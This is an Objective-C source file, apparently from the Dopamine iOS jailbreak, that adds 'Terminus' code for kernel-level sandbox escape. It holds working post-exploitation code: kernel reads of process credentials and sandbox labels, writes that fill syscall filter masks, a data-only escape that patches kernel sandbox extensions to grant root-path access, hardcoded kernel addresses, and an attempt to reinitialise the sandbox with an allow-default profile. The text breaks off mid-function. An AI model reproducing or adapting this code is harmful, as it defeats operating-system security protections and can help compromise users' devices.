//
//  Jailbreaker.m
//  Dopamine
//
//  Created by Lars Fröder on 10.01.24.
//

#import "DOJailbreaker.h"
#import "DOTerminusMCP.h"
#import "DOEnvironmentManager.h"
#import "DOExploitManager.h"
#import "DOUIManager.h"
#import "DOPreferenceManager.h"
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <signal.h>
#import <grp.h>
#import <unistd.h>
#import <errno.h>
#import <stdlib.h>
#import <string.h>
#import <compression.h>
#import <xpf/xpf.h>
#import <dlfcn.h>
#import <libjailbreak/codesign.h>
#import <libjailbreak/primitives.h>
#import <libjailbreak/primitives_IOSurface.h>
#import <libjailbreak/physrw_pte.h>
#import <libjailbreak/physrw.h>
#import <libjailbreak/translation.h>
#import <libjailbreak/kernel.h>
#import <libjailbreak/info.h>
#import <libjailbreak/util.h>
#import <libjailbreak/trustcache.h>
#import <libjailbreak/trustcache_fs.h>
#import <libjailbreak/jbserver_boomerang.h>
#import <libjailbreak/signatures.h>
#import <libjailbreak/jbclient_xpc.h>
#import <libjailbreak/jbclient_mach.h>
#import <libjailbreak/kcall_arm64.h>
#import <libjailbreak/basebin_gen.h>
#import <CoreServices/LSApplicationProxy.h>
#import <sys/utsname.h>
#import "spawn.h"
#import "clock_alarm.h"
#import <IOSurface/IOSurfaceRef.h>
#import <stdarg.h>
#import <sandbox.h>
#import <sys/xattr.h>
#import <fcntl.h>
int posix_spawnattr_set_registered_ports_np(posix_spawnattr_t * __restrict attr, mach_port_t portarray[], uint32_t count);

// Mirror jailbreak stage markers into Terminus's persisted log so a panic still
// leaves the last reached step readable from Documents/terminus.log.
static void DOTerminusLog(NSString *format, ...)
{
    if (!gJBTerminusLogLine) return;
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:arguments];
    va_end(arguments);
    if (line.length) gJBTerminusLogLine(line.UTF8String);
}

// The app container's Documents directory. After a SETEXEC the process runs
// with the spawn environment, where NSDocumentDirectory resolves to
// /var/mobile/Documents (denied by the retained sandbox); the spawn carries the
// real container path in TERMINUS_ROOT_DOCS.
static NSString *DOTerminusDocsPath(void)
{
    const char *override = getenv("TERMINUS_ROOT_DOCS");
    if (override && override[0]) return [NSString stringWithUTF8String:override];
    NSString *path = [[[[NSFileManager defaultManager]
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask]
        firstObject] path];
    return path ?: @"";
}

// Dumps the entitlements the running (ESign-signed) process actually has.
// csops op 7 returns the AMFI os_entitlements XML blob, so this is the view
// the kernel and sandbox use, not just what was in the IPA before signing.
static void DOTerminusDumpEntitlements(void)
{
    uint32_t csFlags = 0;
    if (csops(getpid(), CS_OPS_STATUS, &csFlags, sizeof(csFlags)) == 0) {
        DOTerminusLog(@"entitlements: csflags=%#x platform=%d get-task-allow=%d validated=%d adhoc=%d",
            csFlags,
            (csFlags & CS_PLATFORM_BINARY) != 0,
            (csFlags & CS_GET_TASK_ALLOW) != 0,
            (csFlags & CS_ENTITLEMENTS_VALIDATED) != 0,
            (csFlags & CS_ADHOC) != 0);
    }
    else {
        DOTerminusLog(@"entitlements: CS_OPS_STATUS failed errno=%d (%s)", errno, strerror(errno));
    }

    const size_t capacity = 64 * 1024;
    uint8_t *blob = calloc(1, capacity);
    if (!blob) {
        DOTerminusLog(@"entitlements: blob allocation failed");
        return;
    }

    errno = 0;
    int result = csops(getpid(), CS_OPS_ENTITLEMENTS_BLOB, blob, capacity);
    if (result != 0) {
        DOTerminusLog(@"entitlements: CS_OPS_ENTITLEMENTS_BLOB failed errno=%d (%s)",
            errno, strerror(errno));
        free(blob);
        return;
    }

    // The blob starts with a CS_GenericBlob header; the XML follows it. Find
    // the plist so this works whether the header length is host or network endian.
    uint8_t *xml = NULL;
    for (size_t i = 0; i + 8 < capacity; i++) {
        if (!memcmp(blob + i, "<?xml", 5) || !memcmp(blob + i, "<plist", 6)) {
            xml = blob + i;
            break;
        }
    }
    if (!xml) {
        DOTerminusLog(@"entitlements: no XML plist in csops blob");
        free(blob);
        return;
    }

    size_t xmlLength = strnlen((const char *)xml, capacity - (size_t)(xml - blob));
    NSData *data = [NSData dataWithBytes:xml length:xmlLength];
    NSError *parseError = nil;
    id plist = [NSPropertyListSerialization propertyListWithData:data
                                                        options:NSPropertyListImmutable
                                                         format:NULL
                                                          error:&parseError];
    if (![plist isKindOfClass:[NSDictionary class]]) {
        DOTerminusLog(@"entitlements: plist parse failed (%@), raw length %zu",
            parseError.localizedDescription, xmlLength);
        free(blob);
        return;
    }

    NSDictionary *dict = (NSDictionary *)plist;
    NSArray *keys = [[dict allKeys] sortedArrayUsingSelector:@selector(compare:)];
    DOTerminusLog(@"entitlements: %lu keys: %@",
        (unsigned long)keys.count, [keys componentsJoinedByString:@","]);
    id iokit = dict[@"com.apple.security.exception.iokit-user-client-class"];
    if ([iokit isKindOfClass:[NSArray class]]) {
        DOTerminusLog(@"entitlements: iokit=%@",
            [(NSArray *)iokit componentsJoinedByString:@","]);
    }
    DOTerminusLog(@"entitlements: no-sandbox=%d platform-application=%d EVA=%d IML=%d",
        [dict[@"com.apple.private.security.no-sandbox"] boolValue],
        [dict[@"platform-application"] boolValue],
        [dict[@"com.apple.developer.kernel.extended-virtual-addressing"] boolValue],
        [dict[@"com.apple.developer.kernel.increased-memory-limit"] boolValue]);
    free(blob);
}

// Reads the process's MAC label/syscall masks straight out of the kernel.
// A set syscall bit means the sandbox policy is skipped for that syscall;
// this tells us whether fork/exec are blocked before mac_proc_check_fork or
// by the sandbox label itself.
static void DOTerminusDumpKernelSandboxState(void)
{
    uint64_t proc = proc_self();
    if (!proc) {
        DOTerminusLog(@"sandbox: proc_self returned 0");
        return;
    }

    uint64_t procRo = 0;
    uint64_t ucred = 0;
    uint64_t label = 0;
    uint64_t mask = 0;
    if (koffsetof(proc, proc_ro)) {
        procRo = kread_ptr(proc + koffsetof(proc, proc_ro));
    }
    if (procRo && koffsetof(proc_ro, ucred)) {
        ucred = kread_ptr(procRo + koffsetof(proc_ro, ucred));
    }
    if (ucred && koffsetof(ucred, label)) {
        label = kread_ptr(ucred + koffsetof(ucred, label));
    }
    if (procRo && koffsetof(proc_ro, syscall_filter_mask)) {
        mask = kread_ptr(procRo + koffsetof(proc_ro, syscall_filter_mask));
    }

    uint32_t sandboxSlot = 0;
    uint64_t slotValue = 0;
    if (label) {
        uint64_t slotAddress = 0xfffffff0083c3fe4ULL + gSystemInfo.kernelConstant.slide;
        sandboxSlot = kread32(slotAddress);
        if (sandboxSlot < 8) {
            slotValue = kread64(label + 8 + (uint64_t)sandboxSlot * 8);
        }
    }
    BOOL hasSandboxLabel = slotValue != 0 && slotValue != ~0ULL;

    int forkBit = -1, execBit = -1, spawnBit = -1;
    if (mask) {
        uint8_t forkByte = kread8(mask + (2 >> 3));
        uint8_t execByte = kread8(mask + (59 >> 3));
        uint8_t spawnByte = kread8(mask + (244 >> 3));
        forkBit = (forkByte >> (2 & 7)) & 1;
        execBit = (execByte >> (59 & 7)) & 1;
        spawnBit = (spawnByte >> (244 & 7)) & 1;
    }

    DOTerminusLog(@"sandbox: proc=%#llx proc_ro=%#llx ucred=%#llx label=%#llx slot=%u slotValue=%#llx sandboxLabel=%d",
        proc, procRo, ucred, label, sandboxSlot, slotValue, hasSandboxLabel);
    DOTerminusLog(@"sandbox: bsdMask=%#llx forkBit=%d execBit=%d spawnBit=%d",
        mask, forkBit, execBit, spawnBit);
}

// Asks the kernel Sandbox policy to evaluate the operations directly, so the
// log shows whether a route is denied by this process's profile before any
// process transition is attempted. Returns YES if process-exec looks allowed.
static int DOTerminusSandboxCheck(const char *operation, int filter, const char *path)
{
    errno = 0;
    int result = sandbox_check(getpid(), operation, filter, path);
    int savedErrno = errno;
    DOTerminusLog(@"sandbox-check: %s filter=%d path=%s -> %d errno=%d (%s)",
        operation, filter, path ?: "(none)", result, savedErrno, strerror(savedErrno));
    return result;
}

static BOOL gDOTerminusSandboxForkAllowed = NO;
static BOOL gDOTerminusSandboxExecAllowed = NO;
static BOOL gDOTerminusAppExecAllowed = NO;

static BOOL DOTerminusDumpSandboxChecks(void)
{
    gDOTerminusSandboxForkAllowed =
        (DOTerminusSandboxCheck("process-fork", SANDBOX_CHECK_NO_REPORT, NULL) == 0);
    DOTerminusSandboxCheck("process-exec-update-label", SANDBOX_CHECK_NO_REPORT, NULL);

    NSString *appPath = [NSBundle mainBundle].executablePath ?: @"";
    const char *paths[] = {
        "/bin/sh",
        "/bin/ls",
        "/usr/bin/id",
        "/bin/ps",
        "/usr/libexec/launchd",
        "/usr/libexec/amfid",
        appPath.UTF8String
    };
    BOOL execAllowed = NO;
    BOOL appExecAllowed = NO;
    for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        if (!paths[i] || !paths[i][0]) continue;
        int starResult = DOTerminusSandboxCheck("process-exec*", SANDBOX_FILTER_PATH, paths[i]);
        int bareResult = DOTerminusSandboxCheck("process-exec", SANDBOX_FILTER_PATH, paths[i]);
        if (starResult == 0 || bareResult == 0) execAllowed = YES;
        if (appPath.length && strcmp(paths[i], appPath.UTF8String) == 0 &&
            (starResult == 0 || bareResult == 0)) {
            appExecAllowed = YES;
        }
    }

    NSString *documentsDirectory = [[[[NSFileManager defaultManager]
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask] firstObject] path];
    if (documentsDirectory.length) {
        NSString *probePath = [documentsDirectory stringByAppendingPathComponent:@"setexec.log"];
        DOTerminusSandboxCheck("file-write-data", SANDBOX_FILTER_PATH, probePath.UTF8String);
    }

    // Try the profile reinitialization API. On a process that already carries
    // a sandbox label the Sandbox kext normally returns EPERM
    // (forbidden-sandbox-reinit); a success here would mean the label was
    // replaced by the allow-default profile.
    typedef int (*sandbox_init_fn)(const char *, uint64_t, char **);
    sandbox_init_fn initFunction = (sandbox_init_fn)dlsym(RTLD_DEFAULT, "sandbox_init");
    if (initFunction) {
        char *initError = NULL;
        errno = 0;
        int initResult = initFunction("(version 1)\n(allow default)\n", 0, &initError);
        int initErrno = errno;
        DOTerminusLog(@"sandbox-init: allow-default result=%d errno=%d (%s) error=%s",
            initResult, initErrno, strerror(initErrno), initError ?: "(none)");
    }
    else {
        DOTerminusLog(@"sandbox-init: sandbox_init symbol not found");
    }
    gDOTerminusSandboxExecAllowed = execAllowed;
    gDOTerminusAppExecAllowed = appExecAllowed;
    return execAllowed;
}

// SPTM tracks a frame type for every physical page it manages. Comparing the
// type of a kernel-collection page (__DATA_CONST) with known-writable pages
// (proc, __DATA) and known read-only pages (ucred/label RO zones) tells us
// whether the physical aperture can write the sandbox policy configuration
// directly or whether it is held read-only by SPTM.
static void DOTerminusLogSPTMFrame(const char *name, uint64_t va)
{
    if (!va) {
        DOTerminusLog(@"sptm-frame: %s unavailable", name);
        return;
    }
    uint64_t pa = kvtophys(va);
    if (!pa) {
        DOTerminusLog(@"sptm-frame: %s va %#llx has no pa", name, va);
        return;
    }
    uint64_t frame = pa_to_sptm_frame(pa);
    if (!frame) {
        DOTerminusLog(@"sptm-frame: %s va %#llx pa %#llx has no frame", name, va, pa);
        return;
    }
    uint32_t typeOffset = koffsetof(sptm_frame, type);
    uint8_t type = kread8(frame + typeOffset);
    uint32_t level = kread32(frame + koffsetof(sptm_frame, level));
    uint32_t nested = kread32(frame + koffsetof(sptm_frame, nested_refcnt));
    uint32_t refs = kread32(frame + koffsetof(sptm_frame, mapping_refcnt));
    DOTerminusLog(@"sptm-frame: %s va %#llx pa %#llx pidx %#llx frame %#llx type %u level %u nested %u refs %u",
        name, va, pa, pa_index(pa), frame, type, level, nested, refs);
}

static void DOTerminusDumpSPTMFrames(void)
{
    uint64_t proc = proc_self();
    uint64_t procRo = proc ? kread_ptr(proc + koffsetof(proc, proc_ro)) : 0;
    uint64_t ucred = procRo ? kread_ptr(procRo + koffsetof(proc_ro, ucred)) : 0;
    uint64_t label = ucred ? kread_ptr(ucred + koffsetof(ucred, label)) : 0;
    uint64_t slide = gSystemInfo.kernelConstant.slide;

    DOTerminusLog(@"sptm-frame: frame_table=%#llx frame_type_off=%u descriptor_size=%u vm_first_phys=%#llx",
        kread64(ksymbol(libsptm_frame_table)),
        koffsetof(sptm_frame, type),
        gSystemInfo.kernelStruct.sptm_frame_type_descriptor.struct_size,
        kread64(ksymbol(vm_first_phys)));

    DOTerminusLogSPTMFrame("kernel-text", gSystemInfo.kernelConstant.base);
    DOTerminusLogSPTMFrame("kernel-data", ksymbol(allproc));
    DOTerminusLogSPTMFrame("mac_proc_enforce", 0xfffffff00b7281bcULL + slide);
    DOTerminusLogSPTMFrame("sandbox-conf", 0xfffffff0083c4a78ULL + slide);
    DOTerminusLogSPTMFrame("sandbox-ops", 0xfffffff0083c4000ULL + slide);
    DOTerminusLogSPTMFrame("sandbox-slot", 0xfffffff0083c3fe4ULL + slide);
    DOTerminusLogSPTMFrame("proc", proc);
    DOTerminusLogSPTMFrame("ucred", ucred);
    DOTerminusLogSPTMFrame("label", label);
}

// proc_allow_all_syscalls() writes straight to the syscall-mask buffers; on
// SPTM the mask pages are protected (the 3dd0fac run panicked in sb_filter).
// Check the aperture mapping first and only fill masks that are actually RW.
static void DOTerminusTryClearSyscallMasks(void)
{
    uint64_t proc = proc_self();
    if (!proc) return;
    uint64_t procRo = kread_ptr(proc + koffsetof(proc, proc_ro));
    if (!procRo) return;

    // Validate the aperture safety check against two known pages: the proc
    // structure is writable, ucred+svuid is in the read-only kauth_cred zone
    // (the exact write that panicked the earlier builds). If the check
    // disagrees, do not write anything.
    uint64_t ucred = kread_ptr(procRo + koffsetof(proc_ro, ucred));
    int procSafe = gJBTerminusWriteIsSafe ? gJBTerminusWriteIsSafe(proc) : -1;
    int credSafe = (ucred && gJBTerminusWriteIsSafe)
        ? gJBTerminusWriteIsSafe(ucred + koffsetof(ucred, svuid)) : -1;
    DOTerminusLog(@"sandbox: safety probe proc=%d ucred+svuid=%d", procSafe, credSafe);
    if (procSafe != 1 || credSafe != 0) {
        DOTerminusLog(@"sandbox: safety probe mismatch, skipping mask writes");
        return;
    }

    struct {
        const char *name;
        uint64_t offset;
        uint32_t bitCount;
    } masks[] = {
        { "bsd",  koffsetof(proc_ro, syscall_filter_mask),  kconstant(nsysent) },
        { "mach", koffsetof(proc_ro, mach_trap_filter_mask), kconstant(mach_trap_count) },
    };

    for (size_t i = 0; i < sizeof(masks) / sizeof(masks[0]); i++) {
        if (!masks[i].offset || !masks[i].bitCount) continue;
        uint64_t mask = kread_ptr(procRo + masks[i].offset);
        int safe = (mask && gJBTerminusWriteIsSafe) ? gJBTerminusWriteIsSafe(mask) : 0;
        DOTerminusLog(@"sandbox: %s mask=%#llx bits=%u apertureWritable=%d",
            masks[i].name, mask, masks[i].bitCount, safe);
        if (!mask || safe != 1) continue;

        size_t byteCount = (masks[i].bitCount + 7) / 8;
        uint8_t *ones = malloc(byteCount);
        if (!ones) continue;
        memset(ones, 0xff, byteCount);
        int result = kwritebuf(mask, ones, byteCount);
        free(ones);
        DOTerminusLog(@"sandbox: %s mask fill result=%d", masks[i].name, result);
    }
}

// ---------------------------------------------------------------------------
// Data-only sandbox escape using the per-process sandbox extension table.
// The chain and extension layouts are the lara-f2 24A435 layouts:
//   proc -> proc_ro -> ucred -> label -> sandbox -> ext_set (sandbox+0x10).
// Only normally-writable (SPTM type 35) kernel heap objects are modified.
// ---------------------------------------------------------------------------

static BOOL DOTerminusKernelPtr(uint64_t value)
{
    return value != 0 && (value >> 48) == 0xffffULL;
}

static int DOTerminusFrameType(uint64_t va)
{
    if (!va) return -1;
    uint64_t pa = kvtophys(va);
    if (!pa) return -1;
    uint64_t frame = pa_to_sptm_frame(pa);
    if (!frame) return -1;
    if (!koffsetof(sptm_frame, type)) return -1;
    return (int)kread8(frame + koffsetof(sptm_frame, type));
}

static int DOTerminusWriteMode(uint64_t va, size_t length)
{
    if (!va || length == 0) return 0;
    uint64_t last = va + length - 1;
    int firstType = DOTerminusFrameType(va);
    int lastType = DOTerminusFrameType(last);
    if (firstType != lastType) {
        DOTerminusLog(@"sbx: refuse mixed-frame write %#llx..%#llx (SPTM type %d/%d)", va, last, firstType, lastType);
        return 0;
    }
    if (firstType == 35) {
        if (gJBTerminusWriteIsSafe &&
            (gJBTerminusWriteIsSafe(va) != 1 || gJBTerminusWriteIsSafe(last) != 1)) {
            DOTerminusLog(@"sbx: refuse aperture write %#llx..%#llx (page-table safety)", va, last);
            return 0;
        }
        return 1;
    }
    if (firstType == 11) {
        if (!gJBTerminusDirectKwrite || !gJBTerminusWriteIsSafeDirect) {
            DOTerminusLog(@"sbx: refuse direct write %#llx..%#llx (hook unavailable)", va, last);
            return 0;
        }
        int firstSafe = gJBTerminusWriteIsSafeDirect(va);
        int lastSafe = gJBTerminusWriteIsSafeDirect(last);
        if (firstSafe != 1 || lastSafe != 1) {
            DOTerminusLog(@"sbx: refuse direct write %#llx..%#llx (PTE safety %d/%d)", va, last, firstSafe, lastSafe);
            return 0;
        }
        return 2;
    }
    DOTerminusLog(@"sbx: refuse write %#llx..%#llx (SPTM type %d/%d)", va, last, firstType, lastType);
    return 0;
}

static BOOL DOTerminusWriteRangeAllowed(uint64_t va, size_t length)
{
    return DOTerminusWriteMode(va, length) != 0;
}

static BOOL DOTerminusKWrite64Checked(uint64_t va, uint64_t value)
{
    int mode = DOTerminusWriteMode(va, 8);
    if (!mode) return NO;
    if (mode == 2) return gJBTerminusDirectKwrite(va, &value, sizeof(value)) == 0;
    return kwrite64(va, value) == 0;
}

static BOOL DOTerminusKWriteChecked(uint64_t va, const void *bytes, size_t length)
{
    int mode = DOTerminusWriteMode(va, length);
    if (!mode) return NO;
    if (mode == 2) return gJBTerminusDirectKwrite(va, bytes, length) == 0;
    return kwritebuf(va, bytes, length) == 0;
}

static BOOL DOTerminusReadString(uint64_t addr, char *out, size_t outSize)
{
    if (!out || outSize < 2) return NO;
    out[0] = 0;
    if (!DOTerminusKernelPtr(addr)) return NO;
    size_t readSize = outSize - 1;
    if (readSize > 64) readSize = 64;
    memset(out, 0, outSize);
    if (kreadbuf(addr, out, readSize) != 0) return NO;
    out[outSize - 1] = 0;
    return YES;
}

static BOOL DOTerminusVerifySandboxEscape(const char *tag)
{
    const char *probe = "/private/var/mobile/.terminus_sbx_test";
    errno = 0;
    int fd = open(probe, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    int openErrno = errno;
    if (fd < 0) {
        DOTerminusLog(@"sbx[%s]: open %s failed fd=%d errno=%d (%s)",
            tag, probe, fd, openErrno, strerror(openErrno));
        return NO;
    }
    const char *payload = "terminus-sbx";
    ssize_t wrote = write(fd, payload, strlen(payload));
    errno = 0;
    int xr = setxattr(probe, "com.apple.terminus.sbx", "1", 1, 0, 0);
    int xerrno = errno;
    if (xr == 0) removexattr(probe, "com.apple.terminus.sbx", 0);
    close(fd);
    unlink(probe);
    DOTerminusLog(@"sbx[%s]: open ok fd=%d wrote=%zd xattr=%d errno=%d",
        tag, fd, wrote, xr, xerrno);
    return YES;
}

static void DOTerminusListDirectory(const char *path);

static void DOTerminusLogSBXReadTest(void)
{
    const char *paths[] = {
        "/private/var/db/com.apple.xpc.launchd/disabled.plist",
        "/usr/bin/id",
        "/private/var/mobile/Library/Preferences",
        "/System/Library/LaunchDaemons",
        "/bin/sh",
        "/bin/ls",
        "/bin/ps",
        "/usr/libexec/launchd",
        "/usr/libexec/amfid",
        "/usr/bin/env"
    };
    for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        errno = 0;
        struct stat st;
        int r = stat(paths[i], &st);
        int se = errno;
        errno = 0;
        int fd = open(paths[i], O_RDONLY);
        int oe = errno;
        DOTerminusLog(@"sbx-read: %s stat=%d errno=%d mode=%#o uid=%u open=%d errno=%d",
            paths[i], r, se, r == 0 ? st.st_mode : 0, r == 0 ? st.st_uid : 0, fd, oe);
        if (fd >= 0) close(fd);
    }
    DOTerminusListDirectory("/bin");
    DOTerminusListDirectory("/usr/bin");
    DOTerminusListDirectory("/usr/libexec");
    DOTerminusListDirectory("/var/jb");
}

// After the seeded "/" extension is held, enumerate the platform binaries that
// actually exist on iOS 27 (there is no /bin/sh or /bin/ls). Used to pick
// SETEXEC probe targets and to see whether a bootstrap tree is present.
static void DOTerminusListDirectory(const char *path)
{
    NSError *error = nil;
    NSArray<NSString *> *items = [[NSFileManager defaultManager]
        contentsOfDirectoryAtPath:[NSString stringWithUTF8String:path] error:&error];
    if (!items) {
        DOTerminusLog(@"lsdir: %s failed: %@", path,
            error.localizedDescription ?: @"(nil)");
        return;
    }
    NSUInteger limit = MIN(items.count, (NSUInteger)80);
    NSArray<NSString *> *head = [items subarrayWithRange:NSMakeRange(0, limit)];
    DOTerminusLog(@"lsdir: %s count=%lu shown=%lu [%@]", path,
        (unsigned long)items.count, (unsigned long)limit,
        [head componentsJoinedByString:@","]);
}

// The SETEXEC probe replaces this process with a platform binary, so the
// evidence of whether that image reached userland has to be a filesystem side
// effect. /usr/bin/truncate creates the marker with the exec'd process's uid
// as its owner; the next launch stats it here, after the sandbox escape.
static void DOTerminusCheckExecMarker(NSString *docsPath)
{
    if (docsPath.length == 0) return;
    struct stat st;
    NSString *marker = [docsPath stringByAppendingPathComponent:@"terminus.exec.trunc"];
    errno = 0;
    int r = stat(marker.fileSystemRepresentation, &st);
    if (r != 0) {
        DOTerminusLog(@"execmarker: %@ missing errno=%d (%s)",
            marker.lastPathComponent, errno, strerror(errno));
    } else {
        DOTerminusLog(@"execmarker: %@ size=%lld uid=%u gid=%u mode=%#o mtime=%lld",
            marker.lastPathComponent, (long long)st.st_size, st.st_uid, st.st_gid,
            st.st_mode, (long long)st.st_mtime);
    }
    // Second target of the same truncate argv: /private/var/db is root-owned
    // and outside every writable sandbox path, so this marker only appears if
    // the exec'd image ran as uid 0 without the app's sandbox profile.
    NSString *rootMarker = @"/private/var/db/terminus.exec.rootmarker";
    errno = 0;
    r = stat(rootMarker.fileSystemRepresentation, &st);
    if (r != 0) {
        DOTerminusLog(@"execmarker: %@ missing errno=%d (%s)",
            rootMarker.lastPathComponent, errno, strerror(errno));
        return;
    }
    DOTerminusLog(@"execmarker: %@ size=%lld uid=%u gid=%u mode=%#o mtime=%lld",
        rootMarker.lastPathComponent, (long long)st.st_size, st.st_uid, st.st_gid,
        st.st_mode, (long long)st.st_mtime);
    NSData *evidence = [NSData dataWithContentsOfFile:rootMarker];
    if (evidence) {
        NSString *copy = [docsPath stringByAppendingPathComponent:
            @"terminus.exec.rootmarker"];
        if ([evidence writeToFile:copy atomically:YES]) {
            DOTerminusLog(@"execmarker: exposed rootmarker (%lu bytes)",
                (unsigned long)evidence.length);
        }
    }
}

// Copy the newest crash/termination reports into Documents so a run that
// replaces or kills this process can still be diagnosed from Files. The
// escaped read-write "/" extension makes the mobile-owned crash directories
// readable even though they live outside the app container.
static void DOTerminusCopyCrashReports(void)
{
    NSArray<NSString *> *documents = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES);
    if (!documents.count) return;
    NSString *destDir = [documents.firstObject stringByAppendingPathComponent:@"crashreports"];
    [[NSFileManager defaultManager] createDirectoryAtPath:destDir
                              withIntermediateDirectories:YES attributes:nil error:nil];
    const char *dirs[] = {
        "/var/mobile/Library/Logs/CrashReporter",
        "/private/var/mobile/Library/Logs/CrashReporter",
        "/var/mobile/Library/Logs/DiagnosticReports",
        "/private/var/mobile/Library/Logs/DiagnosticReports",
    };
    NSUInteger copied = 0;
    for (size_t i = 0; i < sizeof(dirs) / sizeof(dirs[0]); i++) {
        NSString *dir = [NSString stringWithUTF8String:dirs[i]];
        NSFileManager *fm = [NSFileManager defaultManager];
        NSError *listError = nil;
        NSArray<NSString *> *items = [fm contentsOfDirectoryAtPath:dir error:&listError];
        if (!items.count) {
            DOTerminusLog(@"crashlogs: %s entries=0 err=%@", dirs[i],
                listError.localizedDescription ?: @"(none)");
            continue;
        }
        NSArray<NSString *> *sorted = [items sortedArrayUsingComparator:
            ^NSComparisonResult(NSString *a, NSString *b) {
                NSDictionary *da = [fm attributesOfItemAtPath:
                    [dir stringByAppendingPathComponent:a] error:nil];
                NSDictionary *db = [fm attributesOfItemAtPath:
                    [dir stringByAppendingPathComponent:b] error:nil];
                NSDate *ta = da[NSFileModificationDate];
                NSDate *tb = db[NSFileModificationDate];
                return [(tb ?: [NSDate distantPast]) compare:(ta ?: [NSDate distantPast])];
            }];
        NSUInteger limit = MIN(sorted.count, (NSUInteger)6);
        DOTerminusLog(@"crashlogs: %s entries=%lu", dirs[i], (unsigned long)items.count);
        for (NSUInteger k = 0; k < limit; k++) {
            NSString *name = sorted[k];
            NSString *src = [dir stringByAppendingPathComponent:name];
            NSDictionary *attrs = [fm attributesOfItemAtPath:src error:nil];
            unsigned long long size = [attrs[NSFileSize] unsignedLongLongValue];
            if (size == 0 || size > 8 * 1024 * 1024) continue;
            NSString *dst = [destDir stringByAppendingPathComponent:
                [NSString stringWithFormat:@"%zu_%@", i, name]];
            if ([fm copyItemAtPath:src toPath:dst error:nil]) {
                copied++;
                DOTerminusLog(@"crashlogs: copied %s/%@ (%llu B)", dirs[i], name, size);
            }
        }
    }
    DOTerminusLog(@"crashlogs: copied=%lu", (unsigned long)copied);
}

// A SETEXEC'd image can end up with a sandbox label that cannot write the app
// container, and the old task dies with the transition, so its breadcrumbs and
// log tail would otherwise be unreachable. Terminus mirrors both the log and
// the root-transition markers to /private/var/tmp; once this process holds the
// escaped read-write "/" extension it can read them back and publish them in
// Documents, where the Files app can reach them on the next launch.
static void DOTerminusPublishTmpBreadcrumbs(NSString *tag)
{
    NSString *docs = DOTerminusDocsPath();
    if (!docs.length) return;
    NSArray<NSArray<NSString *> *> *files = @[
        @[ @"/private/var/tmp/terminus.root.enter", @"terminus.root.enter" ],
        @[ @"/private/var/tmp/terminus.log", @"terminus.tmp.prev.log" ],
        @[ @"/private/var/tmp/terminus.sh.out", @"terminus.sh.prev.out" ],
    ];
    for (NSArray<NSString *> *pair in files) {
        NSData *data = [NSData dataWithContentsOfFile:pair[0]];
        if (!data.length) continue;
        NSString *destination = [docs stringByAppendingPathComponent:pair[1]];
        if ([data writeToFile:destination atomically:YES]) {
            DOTerminusLog(@"tmp breadcrumb %@: %@ (%lu bytes)", tag, pair[1],
                (unsigned long)data.length);
        }
    }
}


// Kernel request mailbox served by the parent app (Terminus launchd path).
// The root child has no kernel primitives of its own; trustcache work and
// carrier shutdown are requested from the parent that still owns krw.
static int DOTerminusKernelRequest(NSString *op, NSString *arg, int timeoutMs)
{
    NSString *docs = DOTerminusDocsPath();
    if (!docs.length || !op.length) return -1;
    NSString *reqPath = [docs stringByAppendingPathComponent:@"terminus.kern.req"];
    NSString *respPath = [docs stringByAppendingPathComponent:@"terminus.kern.resp"];
    static long long sequence = 0;
    sequence++;
    long long tag = (long long)([[NSDate date] timeIntervalSince1970] * 1000.0)
        + (long long)getpid() * 1000 + (sequence % 1000);
    NSString *payload = [NSString stringWithFormat:@"%lld\n%@\n%@\n",
        tag, op, arg ?: @""];
    [[NSFileManager defaultManager] removeItemAtPath:respPath error:nil];
    NSError *writeError = nil;
    if (![payload writeToFile:reqPath atomically:YES
                     encoding:NSUTF8StringEncoding error:&writeError]) {
        DOTerminusLog(@"kernreq: write failed: %@", writeError.localizedDescription);
        return -2;
    }
    NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:(timeoutMs / 1000.0)];
    while ([deadline timeIntervalSinceNow] > 0) {
        NSString *resp = [NSString stringWithContentsOfFile:respPath
                                                   encoding:NSUTF8StringEncoding
                                                      error:nil];
        if (resp.length) {
            NSArray *lines = [resp componentsSeparatedByString:@"\n"];
            if (lines.count >= 2 && [lines[0] longLongValue] == tag) {
                return [lines[1] intValue];
            }
        }
        usleep(100000);
    }
    DOTerminusLog(@"kernreq: %@ timed out", op);
    return -3;
}

void DOTerminusKernelShutdownParent(void)
{
    DOTerminusKernelRequest(@"shutdown", @"", 15000);
}

// Reads the pid recorded by the previous root-transition attempt and reports
// whether that process still exists (kill(pid, 0) and KERN_PROC_PID). A
// vanished pid after a SETEXEC attempt means the old image died in the kernel;
// a live pid after a diagnostic spawn means the parent stayed alive while the
// root child ran separately.
static void DOTerminusProbeLastPid(void)
{
    NSArray<NSString *> *documents = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES);
    if (!documents.count) return;
    NSString *path = [documents.firstObject stringByAppendingPathComponent:@"terminus.lastpid"];
    NSString *raw = [NSString stringWithContentsOfFile:path encoding:NSUTF8StringEncoding error:nil];
    int pid = raw.intValue;
    if (pid <= 1 || pid == getpid()) return;
    errno = 0;
    int killResult = kill(pid, 0);
    int killErrno = errno;
    BOOL exists = (killResult == 0) || (killErrno == EPERM);
    struct kinfo_proc kp;
    memset(&kp, 0, sizeof(kp));
    size_t kpSize = sizeof(kp);
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_PID, pid };
    int sysctlResult = sysctl(mib, 4, &kp, &kpSize, NULL, 0);
    DOTerminusLog(@"lastpid: pid=%d exists=%d kill=%d errno=%d sysctl=%d name=%.16s",
        pid, exists ? 1 : 0, killResult, killErrno, sysctlResult,
        sysctlResult == 0 ? kp.kp_proc.p_comm : "");
}

static BOOL DOTerminusPatchExtensionPathToRoot(uint64_t ext, const char *tag)
{
    uint64_t data = kread_ptr(ext + 0x40);
    uint64_t dataLen = kread64(ext + 0x48);
    if (!DOTerminusKernelPtr(data) || dataLen == 0) return NO;
    if (!DOTerminusWriteRangeAllowed(data, 2) ||
        !DOTerminusWriteRangeAllowed(ext + 0x48, 8)) {
        return NO;
    }
    uint8_t original[2] = {0};
